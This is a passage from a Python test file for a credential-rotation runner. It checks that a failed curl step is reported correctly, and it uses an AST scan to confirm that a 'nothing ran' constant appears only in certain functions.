    def answer(pipeline, secret):
        asked.append(pipeline[0])
        if not secret:  # the aws tool's history, asked before any step: not kept
            return True, "", ""
        return False, "", rotate_run.NothingRan(f"curl could not be run: {rotate_run.MAYBE_STORED}")

    results = execute(Plan(built.recipe, built.phase, built.inputs, (create,)), False, answer)
    assert [(result.id, result.status) for result in results] == [(create.id, "failed")]
    assert results[0].detail == (
        f"curl could not be run: {rotate_run.MAYBE_STORED}: {rotate_run.NOTHING_RUN}"
    )
    assert asked[-1] == create.pipeline[0] and create.undo[0].pipeline[0] not in asked


def test_that_nothing_ran_is_said_only_where_the_flag_is_set():
    # `execute` keys on `StepResult.nothing_ran`, never on the words. The words are written only where the flag is set:
    # a runner's text that held them would read "nothing is undone" while the undo ran in full (the logic review of
    # PR #27, against #22's tempfile site). So `NOTHING_RUN` is named in run.py only where it is defined, in `_refused`
    # and in `_checked`; and in `_curl_said`, which keeps curl's line from holding the words.
    tree = ast.parse(Path(rotate_run.__file__).read_text(encoding="utf-8"))
    where = {
        function.name
        for function in ast.walk(tree)
        if isinstance(function, ast.FunctionDef)
        for node in ast.walk(function)
        if isinstance(node, ast.Name) and node.id == "NOTHING_RUN"
    }
    defined = [
        node
        for node in tree.body
        if isinstance(node, ast.Assign)
        and any(getattr(t, "id", "") == "NOTHING_RUN" for t in node.targets)
    ]
    assert where == {"_refused", "_checked", "_curl_said"} and len(defined) == 1
